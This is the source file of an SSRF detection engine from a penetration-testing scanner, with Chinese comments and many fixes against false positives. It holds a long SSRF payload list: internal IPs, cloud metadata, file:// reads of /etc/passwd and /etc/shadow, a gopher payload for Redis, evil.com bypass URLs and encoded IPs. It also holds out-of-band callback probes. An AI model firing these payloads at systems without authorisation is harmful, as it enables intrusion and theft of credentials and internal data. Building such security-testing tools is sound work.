# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/net_ssrf_engines.py
"""net_ssrf_engines —— 由 net_engines.py（net_engines）按漏洞家族拆分而来（2026-09-30）。

原模块保留为 re-export 兼容壳；fixture 的 `module:` 字段已同步指向本模块。
"""

import re
import asyncio
import json
import random
import threading
from urllib.parse import quote, unquote
from vulnclaw.core.utils import (
    async_get, async_post, build_attack_url, CLOUD_METADATA_ENDPOINTS,
)
from vulnclaw.core.logger import logger
from vulnclaw.core.settings import settings
from vulnclaw.core.oob_channel import local_oob_ldap_base, wait_local_oob
from vulnclaw.engines.base import (
    BaseEngine, is_server_output, is_likely_reflection,
    find_signature_outside_payload,
)
from typing import Dict, List, Optional, Tuple


#: Must be the same standard - Writing it twice will inevitably drift, and the drifting **general word** is the amplifier of false positives




SSRF_REPLY_SIGNS: tuple = (

    "root:x:0:0", "root:*:0:0", "daemon:/usr/sbin",
    "PATH=/", "HOSTNAME=", "PWD=/",

    "[fonts]", "[extensions]", "for 16-bit app support", "HKEY_LOCAL_MACHINE",

    "SSH-2.0-", "SSH-1.99-",

    "-ERR unknown command", "redis_version:", "# Server",
    "It looks like you are trying to access MongoDB",
    "mysql_native_password",
#    "iam/security-credentials" / "instance/attributes" / "computeMetadata" /
#    "metadata.google.internal" / "100.100.100.200" / "instance-identity" ——
# Treated as "metadata retrieved": 2 of the 3 SSRF in 70 historical sample replays were only due to the response body
# (The signature belongs to the composition of the payload), **must be removed from the signature table, not relying on the caller to strip it first.





    "ami-id", "instance-id",

    '"cluster_name"', '"number_of_nodes"', "Zookeeper version",
    "STAT pid", "STAT version",

    "redis_version",
)



_SSRF_NON_INDICATOR_SIGNS = frozenset((
    "PATH=/", "HOSTNAME=", "PWD=/", "# Server",
    "metadata.google.internal", "100.100.100.200", "latest/meta-data",
))


#: Pending-review reason for blind OOB probes that produced no callback.
PENDING_REVIEW_REASON_OOB = "oob_unconfirmed"

#: In-process ledger of unconfirmed engine hits: these are never findings.
_PENDING_REVIEW: List[Dict] = []
_PENDING_REVIEW_LOCK = threading.Lock()

#: Append entries to the shared JSONL ledger (unit tests switch this off).
PENDING_REVIEW_PERSIST = True


def _persist_pending_review(entry: Dict) -> None:
    # Best effort only: ledger persistence must never affect a running scan.
    if not PENDING_REVIEW_PERSIST:
        return
    try:
        from vulnclaw.core.pending_review import ledger_path
        path = ledger_path(str(entry.get("url") or ""))
        with open(path, "a", encoding="utf-8") as fh:
            fh.write(json.dumps(entry, ensure_ascii=False) + "\n")
    except Exception:  # noqa: BLE001 - persistence failures stay silent by design
        pass


def record_pending_review(finding: Dict, reason: str = PENDING_REVIEW_REASON_OOB,
                          extra: Optional[Dict] = None) -> Dict:
    # Record an unconfirmed hit in the pending-review ledger instead of emitting
    # a finding: no callback recorded => not a vulnerability, only a review task.
    try:
        from vulnclaw.core.pending_review import build_entry
        entry = build_entry(kind="finding", reason=reason, finding=finding, extra=extra)
    except Exception:  # noqa: BLE001 - a degraded entry beats a lost signal
        entry = {"kind": "finding", "reason": reason, "status": "open"}
        for key in ("url", "parameter", "payload", "type", "method", "evidence",
                    "engine_confidence"):
            if isinstance(finding, dict) and finding.get(key):
                entry[key] = finding[key]
        if extra:
            entry["extra"] = dict(extra)
    with _PENDING_REVIEW_LOCK:
        _PENDING_REVIEW.append(entry)
        _persist_pending_review(entry)
    return entry


def pending_review_entries() -> List[Dict]:
    with _PENDING_REVIEW_LOCK:
        return [dict(e) for e in _PENDING_REVIEW]


def drain_pending_review() -> List[Dict]:
    with _PENDING_REVIEW_LOCK:
        out = [dict(e) for e in _PENDING_REVIEW]
        del _PENDING_REVIEW[:]
    return out


class SSRFEngine(BaseEngine):
    """SSRF 服务端请求伪造检测引擎

    能力边界声明（2026-09-15 评审补录）
    - can_detect: HTTP/HTTPS 内网 IP/段回连（127.0.0.1、10/172/192 段、IPv6）、file:// 本地文件读取、云元数据端点、dict/gopher/ftp 等非 HTTP 协议、URL 绕过与地址变形（整数/十六进制 IP、DNS rebind）；命中可由交互式回显或 OOB 盲打（Interactsh / 本地回环）确认。
    - cannot_detect: 服务端不出网且无任何回显时无法确认（OOB 无效）；加密/不可解包的 HTTPS 链路中回连特征不可见；WAF 拦截使注入参数不生效；非参数级上下文（纯 GET 无注入点）不在覆盖范围。
    - 前置条件: 存在可由服务端作为请求目标发出去的 URL 类参数（url/path/redirect/callback 等）；服务端需会出站请求（DNS/HTTP OOB 通道可用或响应会回显）；目标可达。
    """

    name = "ssrf"
    description = "SSRF 服务端请求伪造检测引擎"

    #: 模式C（只追加不替代）：`oob-param-based-interaction` 与引擎的 OOB 盲打是**同类事实**
    #: （参数注入回调 URL ⇒ 看 interactsh 回连），但它是 info 档、collaborator-everywhere 泛 OOB，
    #: 引擎判据更窄更实（云元数据键/内网特征/端口差分）。所以模板命中只做**背书**，
    #: 没命中**不能**否定引擎结论（模板只有一条泛 OOB 通道，引擎还有带内/云元数据/端口差分）。
    NUCLEI_TEMPLATE_IDS = ("oob-param-based-interaction",)
    #: 生产点：recon 的 TLS 索引线（ssl + 两个文件粒度模板一起跑）
    NUCLEI_REQUIRED_SLICES = ("http/vulnerabilities/generic",)

# History: The original max_payloads=20 would truncate the protocol/transform/port segment as a whole, causing real scanning
#
# （SSH/MySQL/PostgreSQL/Redis/MongoDB/ES/Kafka/Zookeeper/Memcached）
#
# Regression lock: tests/test_ssrf_payload_coverage.py asserts full reachability of the port segment.


# （SSH/MySQL/PostgreSQL/Redis/MongoDB/ES/Kafka/Zookeeper/Memcached）






#





    max_payloads = None


    priority_params = [
        "url", "path", "redirect", "redirect_uri", "callback", "return",
        "next", "goto", "src", "source", "file", "load", "fetch",
        "proxy", "dest", "target", "link", "href", "image", "img",
        "avatar", "profile_picture", "photo", "cover", "thumbnail",
        "download", "export", "import", "backup", "restore",
        "webhook", "callback_url", "return_url", "success_url",
        "failure_url", "error_url", "cancel_url"
    ]

# ===== SSRF Payload =====
    payloads = [

        ("http://127.0.0.1", "localhost"),
        ("http://127.0.0.1:80", "localhost:80"),
        ("http://127.0.0.1:8080", "localhost:8080"),
        ("http://127.0.0.1:443", "localhost:443"),
        ("http://0.0.0.0", "0.0.0.0"),
        ("http://localhost", "localhost域名"),
        ("http://localhost:8080", "localhost域名:8080"),
        ("http://[::1]", "IPv6 localhost"),
        ("http://[::1]:8080", "IPv6 localhost:8080"),


        ("http://10.0.0.1", "10.0.0.1"),
        ("http://10.0.0.1:80", "10.0.0.1:80"),
        ("http://10.0.0.2", "10.0.0.2"),
        ("http://172.16.0.1", "172.16.0.1"),
        ("http://172.17.0.1", "172.17.0.1"),
        ("http://172.18.0.1", "172.18.0.1"),
        ("http://192.168.1.1", "192.168.1.1"),
        ("http://192.168.1.1:80", "192.168.1.1:80"),
        ("http://192.168.0.1", "192.168.0.1"),
        ("http://192.168.100.1", "192.168.100.1"),

# ===== Cloud metadata (uniform authoritative list, avoid inconsistency with cloud container/business logic engine hard coding) =====
        *CLOUD_METADATA_ENDPOINTS,


        ("file:///etc/passwd", "file协议-passwd"),
        ("file:///etc/hosts", "file协议-hosts"),
        ("file:///proc/self/environ", "file协议-environ"),
        ("file:///c:/windows/win.ini", "file协议-win.ini"),
        ("file:///etc/shadow", "file协议-shadow"),
        ("file:///var/log/apache/access.log", "file协议-apache日志"),
        ("file:///var/log/nginx/access.log", "file协议-nginx日志"),


        ("dict://127.0.0.1:6379/info", "dict协议-Redis"),
        ("dict://127.0.0.1:3306", "dict协议-MySQL"),
        ("dict://127.0.0.1:5432", "dict协议-PostgreSQL"),
        ("gopher://127.0.0.1:6379/_*2%0d%0a$4%0d%0ainfo%0d%0a", "gopher协议-Redis"),
        ("ftp://127.0.0.1", "ftp协议"),
        ("ftp://127.0.0.1:21", "ftp协议:21"),
        ("ftp://anonymous:anonymous@127.0.0.1", "ftp匿名登录"),
        ("http://localhost:9200", "Elasticsearch"),
        ("http://localhost:5601", "Kibana"),
        ("http://localhost:9090", "Prometheus"),
        ("http://localhost:3000", "Grafana"),
        ("http://localhost:8080/actuator/env", "Spring Actuator"),
        ("http://localhost:8080/druid/index.html", "Druid监控"),


        ("http://127.0.0.1@evil.com", "@绕过"),
        ("http://evil.com@127.0.0.1", "@绕过反向"),
        ("http://127.0.0.1#evil.com", "#绕过"),
        ("http://127.0.0.1.evil.com", "域名伪装"),
        ("http://127.0.0.1%23evil.com", "%23绕过"),
        ("http://127.0.0.1%2f..", "路径绕过"),
        ("http://127.0.0.1/../evil.com", "目录绕过"),
        ("http://127.0.0.1:80@evil.com", "端口绕过"),


        ("http://127.0.0.1.nip.io", "DNS rebind(nip.io)"),
        ("http://localtest.me", "DNS rebind(localtest.me)"),
        ("http://rebind-vlcc.internal", "DNS rebind(内网域名)"),


        ("http://2130706433", "整数IP-127.0.0.1"),
        ("http://2130706433:8080", "整数IP-127.0.0.1:8080"),
        ("http://0x7f000001", "十六进制IP"),
        ("http://0x7f000001:8080", "十六进制IP:8080"),
        ("http://0x7f.0.0.1", "十六进制分段IP"),
        ("http://0x7f.0.0.1:8080", "十六进制分段IP:8080"),
        ("http://127.1", "短IP"),
        ("http://127.1:8080", "短IP:8080"),
        ("http://0177.0.0.1", "八进制IP"),
        ("http://0177.0.0.1:8080", "八进制IP:8080"),


        ("http://127.0.0.1:22", "SSH端口"),
        ("http://127.0.0.1:3306", "MySQL端口"),
        ("http://127.0.0.1:5432", "PostgreSQL端口"),
        ("http://127.0.0.1:6379", "Redis端口"),
        ("http://127.0.0.1:27017", "MongoDB端口"),
        ("http://127.0.0.1:9200", "Elasticsearch端口"),
        ("http://127.0.0.1:9092", "Kafka端口"),
        ("http://127.0.0.1:2181", "Zookeeper端口"),
        ("http://127.0.0.1:11211", "Memcached端口"),
    ]




# → phases_executor.py:3304 `engine.max_payloads = payload_limit`（=10）








# → phases_executor.py:3304 `engine.max_payloads = payload_limit`（=10）
# Payload order: Intranet IP (0-8) / Intranet segment (9-18) / **Cloud metadata (19+)** / file /
    SSRF_PAYLOAD_FAMILY_REPS = (
        "http://169.254.169.254/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://169.254.169.254/metadata/instance?api-version=2021-02-01",  # Azure
        "file:///etc/passwd",
        "dict://127.0.0.1:6379/info",
        "gopher://127.0.0.1:6379/_*2%0d%0a$4%0d%0ainfo%0d%0a",
        "http://127.0.0.1@evil.com",
        "http://127.0.0.1.nip.io",  # DNS rebind
        "http://2130706433",
        "http://127.0.0.1:22",
    )

    def get_payloads(self, param: str = None, max_count: int = None):
        """家族保全版截断（覆盖 base.py:796）。

        base.py:807 的 `payloads[:max_count]` 会把云元数据/协议/变形/端口段整段
        切掉（依据见 SSRF_PAYLOAD_FAMILY_REPS 上方注释与 probe_ssrf_limit.py 实测）。
        此处在**原预算内**按家族替换出席位：
          · 缺席家族的代表排在**最前**（超时/早停场景下先拿到高价值家族）；
          · 再用原 head 补满预算；**总数恒等于原 `_limit`，一条不多发**。

        这也是 tests/test_engines_core.py:1503（负例请求数上限 10）与
        tests/test_engine_adversarial.py:153（500 基线 ≤14）的硬约束所在：
        「保家族」绝不能变成「多发请求」。因此修法是**预算内替换**而不是追加 ——
        总数严格不超过原 `_limit`，只把 head 里同家族的冗余成员让位给缺席家族的代表。
        """
        _limit = max_count if max_count is not None else self.max_payloads
        head = list(super().get_payloads(param, _limit) or [])
        if _limit is None:
            return head
        try:
            _have = {str(p[0]) for p in head if p}
            _missing = []
            for rep in self.SSRF_PAYLOAD_FAMILY_REPS:
                if rep in _have:
                    continue
                for item in self.payloads or ():
                    if item and str(item[0]) == rep:
                        _missing.append(item)
                        _have.add(rep)
                        break
            if not _missing:
                return head
# The representative of the family is prioritized at the beginning (first come, first served: in scenarios of timeout/early stop, the high-value family is obtained first)
# Then use head to fill up to the original budget; if the missing family exceeds the budget, only the representative is retained, and the total number remains constant and does not increase.
            if len(_missing) >= _limit:
                return [tuple(x) for x in _missing[:_limit]]
            return [tuple(x) for x in _missing] + head[: max(0, _limit - len(_missing))]
        except Exception:  # noqa: BLE001 - Return to base class result on failure to preserve, never affects the main process
            return head









    SSRF_INDICATORS = [
        s for s in SSRF_REPLY_SIGNS if s not in _SSRF_NON_INDICATOR_SIGNS
    ] + ['internal_secret']




# Response codes must fall within **protocol response position** (beginning of line / after prefix '>') and be on the same line
    _SSRF_PROTOCOL_PATTERNS = (
# SMTP / FTP 220 greeting（220 mail.x ESMTP Postfix / 220 ProFTPD 1.3.5）
        re.compile(
            r'(?im)(?:^|>)[ \t]*220[ \t]+[^\r\n]*'
            r'\b(?:esmtp|smtp|proftpd|vsftpd|pure-?ftpd|filezilla)\b'
        ),

        re.compile(
            r'(?im)(?:^|>)[ \t]*250[ \t]*-[ \t]*'
            r'(?:AUTH|PIPELINING|SIZE|STARTTLS|DSN|ENHANCEDSTATUSCODES|8BITMIME)\b'
        ),

        re.compile(
            r'(?im)(?:^|>)[ \t]*(?:421|450|500|502|503|554)[ \t]+[^\r\n]*'
            r'\b(?:esmtp|smtp)\b'
        ),

        re.compile(r'(?i)"(?:ApiVersion|MinAPIVersion|DockerRootDir)"[ \t]*:[ \t]*"\d'),

        re.compile(
            r'(?im)^[ \t]*ssh-(?:rsa|dss|ed25519|ecdsa-sha2-nistp\d+)'
            r'[ \t]+AAAA[A-Za-z0-9+/]{20,}'
        ),

        re.compile(
            r'(?im)^[ \t]*\d+\.\d+\.\d+[ \t]*-[ \t]*'
            r'(?:debug|log|commercial)\b'
        ),

        re.compile(r'(?im)^[ \t]*PostgreSQL[ \t]+\d+\.\d+'),
        re.compile(r'(?im)^[ \t]*MongoDB[ \t]+shell[ \t]+version[ \t]+v\d+\.\d+'),
    )


    _SSRF_CLOUD_KEYS = (
        'ami-id', 'instance-id', 'instance-identity',
        'iam/security-credentials', 'ram/security-credentials',
        'computeMetadata', 'instance/attributes', 'Metadata-Flavor',
    )

# Must be in JSON key-value form ("key": "value") => Page common JS variable names do not match.

    _SSRF_CLOUD_JSON_RE = re.compile(
        r'(?i)"(?P<cloud_key>amiId|instanceId|instanceType|availabilityZone'
        r'|privateIp|reservationId|ownerId|resourceGroupName|subscriptionId'
        r'|vmSize|vmId|azEnvironment|machineType|machineId|projectId)"'
        r'[ \t]*:[ \t]*"'
    )



    _SSRF_CLOUD_JSON_STRONG = frozenset((
        'amiid', 'instancetype', 'availabilityzone', 'reservationid', 'ownerid',
        'resourcegroupname', 'subscriptionid', 'vmsize', 'vmid', 'azenvironment',
        'machinetype', 'machineid', 'projectid',
    ))


    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        """
        检测 SSRF 漏洞

        检测流程：
        1. 快速探测：识别可能的 SSRF 参数
        2. 逐个测试 Payload
        3. 检测响应特征
        4. WAF 检测与绕过
        """
        if isinstance(normal_resp, tuple):
            _normal_status, _normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, _normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)


        if not await self._is_ssrf_param(url, param, parsed_query, session):
            self.log_debug(f"参数 {param} 不像是 SSRF 参数，跳过检测")
            return None


        payloads = self.reorder_payloads_by_param(param)


        if is_static:
            payloads = payloads[:8]




# DNS/HTTP round-robin hit confirms real SSRF (not dependent on response echo, naturally resistant to WAF/CDN filtering);
        interactsh_domain = kwargs.get('interactsh_domain', None)
        from vulnclaw.config import settings as _st
        _local_loop_active = bool(str(_st.oob_base_url or "").strip())
        if interactsh_domain or _local_loop_active:
            oob_finding = await self._test_ssrf_oob(
                url, param, parsed_query, session, interactsh_domain
            )
            if oob_finding:
                return oob_finding


        for payload, desc in payloads:
            if compliant:
                await asyncio.sleep(0.3)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout)

                if isinstance(resp, tuple):
                    status, text = resp[0], resp[1]
                else:
                    status, text = resp.status, await resp.text()






                if not is_server_output(status, text):
                    self.log_debug(f"非服务端响应 (status={status})，跳过 payload: {payload[:30]}")
                    continue


                waf_type = await self.detect_waf(text)
                if waf_type:
                    self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        waf_type, normal_resp
                    )
                    if bypass_result:
                        return bypass_result
                    continue


                stripped_text = self._strip_payload_refl(text, payload)
                # A feature that the BASELINE page already carries is page copy, not
                # evidence of server-side fetching. Live 2026-11-17: an ASP.NET login
                # page produced `SSRF(GCP 元数据)` High because the indicator matched
                # text that was always there. Baseline-present => not a signal.
                _indicator_now = self._has_ssrf_indicator(stripped_text)
                # Only an UNCHANGED response can be page copy. If the body differs from
                # the baseline the indicator may be genuinely new, so keep the legacy
                # behaviour there (test_ssrf_indicator_guard pins those positives).
                if _indicator_now and stripped_text.strip() == str(_normal_text or "").strip():
                    self.log_debug(
                        f"响应与基线逐字相同（页面固有文案）⇒ 不判 SSRF: {payload[:40]}")
                    _indicator_now = False
                if _indicator_now:
                    evidence = self._extract_ssrf_evidence(text, payload)
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'SSRF({desc})',
                        'engine_confidence': '高',
                        'severity': 'High',
                        'confidence': 'high',
                        'evidence': str(evidence) + f' [差分锚点] matched_param={param}; diff_text=内网可达差分：载荷 url={payload} 命中内网回显特征（对照正常请求无此特征）',
                        'matched_param': param,
                        'diff_text': f'内网可达差分：载荷 url={payload} 命中内网回显特征（对照正常请求无此特征）',
                        'diff_ratio': 0.5
                    }


                if (self._is_cloud_metadata(stripped_text)
                        and stripped_text.strip() != str(_normal_text or "").strip()):





                    _cm_diff, _cm_ratio = self.has_response_diff(
                        normal_resp,
                        (status, text, {}),
                        threshold=0.3
                    )
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'SSRF-云元数据({desc})',
                        'engine_confidence': '高',
                        'evidence': f"检测到云元数据: {self._extract_cloud_metadata(text)}",
                        'diff_ratio': _cm_ratio,
                        'cloud_metadata': True
                    }

#
# Cannot produce SSRF finding alone. It must have another real evidence:








#





                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (status, text, {}),
                    threshold=0.3
                )
                if has_diff and len(text) > 100:
                    real_evidence = self._ssrf_reply_evidence(text, payload)
                    if not real_evidence:

                        self.log_debug(
                            f"SSRF 长度变化 {diff_ratio:.1%} 但无内网回显特征 "
                            f"⇒ 不判（反射/回显不足以证明服务端出站）: {param}")
                        continue
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'SSRF-疑似({desc})',
                        'engine_confidence': '中',
                        'evidence': (f"响应长度异常变化 {diff_ratio:.1%}；"
                                     f"且命中内网回显特征: {real_evidence}"),
                        'diff_ratio': diff_ratio,
                        'ssrf_reply_evidence': real_evidence,
                    }

            except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single point of failure must not interrupt the main process
                self.log_debug(f"SSRF 检测异常 {param}: {e}")

        return None

    async def _is_ssrf_param(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session
    ) -> bool:
        """判断参数是否可能用于 SSRF"""

        for p in self.priority_params:
            if p == param.lower():
                return True




        original_value = ""
        try:
            from urllib.parse import parse_qs as _parse_qs, urlsplit as _urlsplit
            _query = _urlsplit(url).query or parsed_query or ""
            original_value = (_parse_qs(_query).get(param) or [""])[0]
        except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single point of failure must not interrupt the main process
            logger.debug("suppressed exception (engine audit)")
        value_lower = (original_value or "").strip().lower()
        if value_lower.startswith(("http://", "https://", "//")):
            return True


        try:
            test_payload = "http://127.0.0.1:8080"
            test_url = build_attack_url(url, param, test_payload, parsed_query)
            resp = await async_get(test_url, session=session, timeout=5)

            if isinstance(resp, tuple):
                text = resp[1]
            else:
                text = await resp.text()


            url_keywords = ['http', 'url', 'redirect', 'location', 'fetch']
            if any(kw in text.lower() for kw in url_keywords):
                return True



            if self._has_ssrf_indicator(text):
                return True
        except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single point of failure must not interrupt the main process
            logger.debug("suppressed exception (engine audit)")





        return False

    @staticmethod
    def _strip_payload_refl(text: str, payload: str) -> str:
        """剥离响应中 payload 的反射形态，返回剩余文本（防回显型误报）。

        与 K 轮'响应出现次数 > payload 内嵌次数才算命中的防御一致：
        payload 里的 localhost/127.0.0.1 被页面原样回显时不构成 SSRF 特征。
        """
        if not text or not payload:
            return text or ""
        out = str(text)
        forms = {
            payload,
            quote(payload, safe=""),
            unquote(payload),
            payload.replace("@", "%40"),
        }
        # Real targets re-encode echoes with LOWERCASE percent hex (%3a%2f) while
        # quote() emits uppercase, so case-sensitive removal left the payload's
        # own tokens in the body. testaspnet echoed the GCP payload exactly this
        # way and computeMetadata then matched the metadata predicate
        # => the SSRF(GCP metadata) false positive.
        for form in sorted((f for f in forms if f), key=len, reverse=True):
            try:
                out = re.sub(re.escape(form), "", out, flags=re.IGNORECASE)
            except Exception:  # noqa: BLE001 - fall back to a literal replace
                out = out.replace(form, "")
        return out

    def _has_ssrf_indicator(self, text: str, payload: str = "") -> bool:
        """检测 SSRF 响应特征（**专用判定**，不是裸子串扫描）。

        三层口径：
        ① 协议应答形态（数字类专用判定）：应答码必须落在**协议应答位置**
           （行首 / 引用前缀后）且同行带协议特征形态 => "220 items" 这类
           普通页面数字不命中，真 SMTP / FTP banner 命中；
        ② 服务 banner / 内网系统文件 / 云元数据的**专有串**
           （SSRF_INDICATORS，与 SSRF_REPLY_SIGNS 同一套证据口径，
           大小写不敏感）；
        ③ 云元数据专有形态（复用 _is_cloud_metadata 单一判据）。

        ⚠️ 历史缺陷（2026-11-08 修复，审计 M9/M10）：旧实现是"表内任意串
        anywhere 命中"，而旧表混着 '220' / 'SSH' / 'ssh' / 'instance' /
        'api-version' / 'HELO' / 'EHLO' / '127.0.0.1' / 'localhost' /
        'MySQL' / 'Redis' / 'root:' 等**泛词** => 任意页面含这些词就报
        High SSRF（误报放大器）。
        """
        body = str(text or "")
        if not body.strip():
            return False


        for pattern in self._SSRF_PROTOCOL_PATTERNS:
            try:
                if pattern.search(body):
                    return True
            except Exception:  # noqa: BLE001 - A single regex exception does not affect the main determination
                continue


        low = body.lower()
        for indicator in self.SSRF_INDICATORS:
            if indicator.lower() in low:
                return True


        if self._is_cloud_metadata(body):
            return True
        return False

    def _extract_ssrf_evidence(self, text: str, payload: str) -> str:
        """提取 SSRF 证据"""

        # Request-side self-proof was removed 2026-11-08 (audit M9/M10): seeing your
        # own injected address echoed back proves reflection, not server-side fetching.
        # Evidence must quote the response, so the caller can judge it.
        _ = re.search(r'http://([^/\s"\']+)', payload)


        for indicator in ['ami-id', 'instance-id', 'meta-data', 'user-data']:
            if indicator in text:
                lines = text.split('\n')
                for line in lines:
                    if indicator in line:
                        return line[:200]

        return text[:200]

    def _is_cloud_metadata(self, text: str) -> bool:
        """检测是否为云元数据响应（**专用判定**：专有键名 / JSON 键形态）。

        ⚠️ 2026-11-08 收紧：旧表含 'meta-data' / 'user-data' / 'project-id' /
        'service-accounts' / 'security-credentials' 等**普通页面也可能出现**的
        泛词 => 正文里出现 "user-data"、"service-accounts" 就被判成云元数据
        SSRF（与 SSRF_INDICATORS 同源的恒真放大器）。
        """
        body = str(text or "")
        if not body.strip():
            return False
        low = body.lower()
        for indicator in self._SSRF_CLOUD_KEYS:
            if indicator.lower() in low:
                return True
        try:
            keys = set()
            for match in self._SSRF_CLOUD_JSON_RE.finditer(body):
                keys.add(match.group("cloud_key").lower())
            if len(keys) >= 2:
                return True
            for key in keys:
                if key in self._SSRF_CLOUD_JSON_STRONG:
                    return True
        except Exception:  # noqa: BLE001 - Regex exceptions do not affect the main judgment
            pass
        return False

# Why whitelist instead of "length change": payload string is reflected by the target page
# Why whitelist instead of "length change": payload string is reflected by the target page







    _SSRF_REPLY_SIGNS: tuple = SSRF_REPLY_SIGNS

    def _ssrf_reply_evidence(self, text: str, payload: str = "") -> str:
        """从响应体里找**只可能来自内网目标**的回显特征。

        返回命中的特征串（截断），找不到返回空串。

        为什么不能用"响应长度变化"代替：那是**恒真判据** ——
        把 payload 注入任意参数，目标页面只要回显该参数，长度就变了。
        实测（hard_lab）：`/input_xss?q=` 因此被报成 `SSRF-疑似(localhost:80)`。
        """
        body = str(text or "")
        if not body:
            return ""
# Criterion boundary: signature must come from **response content**, not from **request**.



        if payload:
            body = self._strip_payload_refl(body, payload)
            if not body.strip():
                return ""
        low = body.lower()
        for sign in self._SSRF_REPLY_SIGNS:
            if sign.lower() in low:
                return sign[:60]

        try:
            cm = self._extract_cloud_metadata(body)
            if cm:
                return ("cloud_metadata:%s" % str(cm)[:50])
        except Exception:  # noqa: BLE001 - Extractor exceptions do not affect the main judgment
            pass
        return ""

    def _extract_cloud_metadata(self, text: str) -> str:
        """提取云元数据内容；**没匹配到就返回空串**。

        ⚠️ 2026-10-28 靶场实测修正：原实现是
            `return '\\n'.join(result[:5]) if result else text[:200]`
        —— 最后那个 `else text[:200]` 让它**永远非空**（返回响应前 200 字节），
        于是任何调用方都会"检测到云元数据"。这是**恒真判据**：
        实测把 `<input value="http://127.0.0.1">` 判成 `cloud_metadata`。
        同类问题在本仓库已出现 4 次（`_chain_upload` / `agent_coordinator`
        上传 / 本文件的长度变化判据 / 本函数），共同点都是"兜底返回值让判据恒真"。
        """
        lines = str(text or "").split('\n')
        result = []
        for line in lines:
            if any(kw in line.lower() for kw in
                   ('ami-id', 'instance-id', 'meta-data', 'user-data')):
                result.append(line)
            if len(result) >= 5:
                break
        return '\n'.join(result[:5]) if result else ""


# ============================================================
# ============================================================
    OOB_PAYLOADS = [
        ("http://{scan_id}.{domain}/", "OOB-DNS/HTTP外带"),
        ("http://{scan_id}.{domain}/ssrf-probe", "OOB-HTTP路径探测"),
        ("http://{scan_id}.{domain}:80/?q=1", "OOB-HTTP带参探测"),
        ("https://{scan_id}.{domain}/", "OOB-HTTPS外带"),
    ]

    def _gen_scan_token(self) -> str:
        """生成短且唯一的 scan_id 用于 OOB 命中配对"""
        return f"sr{random.randint(100000, 999999)}"

    async def _test_ssrf_oob(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session,
        interactsh_domain: str
    ) -> Optional[Dict]:
        """OOB 盲打：向 url/redirect/file 参数注入 http://<scanid>.<interactsh-domain>/

        判定逻辑：
        1. 注入唯一 scan_id 前缀域名，后端若发起请求会触发 DNS 解析与 HTTP 回调；
        2. 短轮询 Interactsh，命中（DNS/HTTP 回调包含 scan_id）即确认真 SSRF；
        3. 未命中返回 None，交由 verify 阶段 do_oob_poll 钩子做长轮询确认。

        本地回环模式：目标在本机/私网时（settings.oob_base_url 已由 scan_runner
        按目标判定启用），远端外带域不可达 → 注入 http://127.0.0.1:{port}/{scan_id}
        并轮询本机 hits 文件，命中即本地实锤。
        """
        from vulnclaw.config import settings as _st
        _local_base = str(_st.oob_base_url or "").strip().rstrip("/")
        _local_hits = str(getattr(_st, "oob_hits_file", "") or "").strip()
        _local_ldap = local_oob_ldap_base()










        _local_ready = bool(_local_base and _local_hits)

        if not interactsh_domain and not _local_ready:
            return None

        from vulnclaw.modules.vuln_scanner.oob_interactsh import get_interactsh_poll

        scan_id = self._gen_scan_token()
# P0 fuse: Skip the entire segment when outgoing is banned - do not send injection requests that are bound to fail, nor wait idly for polling
        from vulnclaw.core.oob_channel import is_oob_blocked, target_key_from_url
        _oob_target = target_key_from_url(url)
        if is_oob_blocked(_oob_target):
            logger.debug(f"SSRF OOB 熔断生效，跳过 {url} 的带外盲打")
            return None



        if _local_ready:
            oob_records = []
            for oob_url, desc in (
                (f"{_local_base}/{scan_id}/", "SSRF-本地HTTP回连"),
                (f"{_local_base}/{scan_id}/ssrf-probe", "SSRF-本地路径探测"),
            ):
                attack_url = build_attack_url(url, param, oob_url, parsed_query)
                try:
                    resp = await async_get(attack_url, session=session, timeout=10, no_retry=True, allow_redirects=False)
                    if isinstance(resp, tuple):
                        oob_records.append((oob_url, resp[0]))
                except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single point of failure must not interrupt the main process
                    logger.debug(f"SSRF OOB 请求失败 {oob_url}: {e}")
            if not oob_records:
                return None

# Hit must come from the **real backlink** of the hits channel (wait_local_oob round-robin hits file)
            if await wait_local_oob(scan_id, timeout=8):
                return {
                    'url': url,
                    'parameter': param,
                    'payload': oob_records[0][0],
                    'type': 'SSRF-OOB本地回环确认',
                    'severity': 'High',
                    'engine_confidence': '高',
                    'confidence': 'high',
                    'evidence': (
                        f"本地监听器命中 scan_id={scan_id}"
                        f"（{'HTTP/TCP' if _local_ldap else 'HTTP'} 回连）: "
                        f"{oob_records[0][0]}"
                    ),
                    'diff_ratio': 0.9,
                    'oob_confirmed': True,
                    'method': 'oob_ssrf'
                }
            return None


        oob_records = []


        _dom = str(interactsh_domain or "").strip()
        if "/" in _dom:
            _host, _uid = _dom.split("/", 1)
            _probe_targets = [
                (f"http://{_host}/{_uid}/{scan_id}/", "OOB-HTTP外带"),
                (f"https://{_host}/{_uid}/{scan_id}/", "OOB-HTTPS外带"),
                (f"http://{_host}/{_uid}/{scan_id}/ssrf-probe", "OOB-HTTP路径探测"),
            ]
        else:
            _probe_targets = [
                (tpl.format(scan_id=scan_id, domain=_dom), d) for tpl, d in self.OOB_PAYLOADS
            ]

        for oob_payload, desc in _probe_targets:
            oob_url = oob_payload
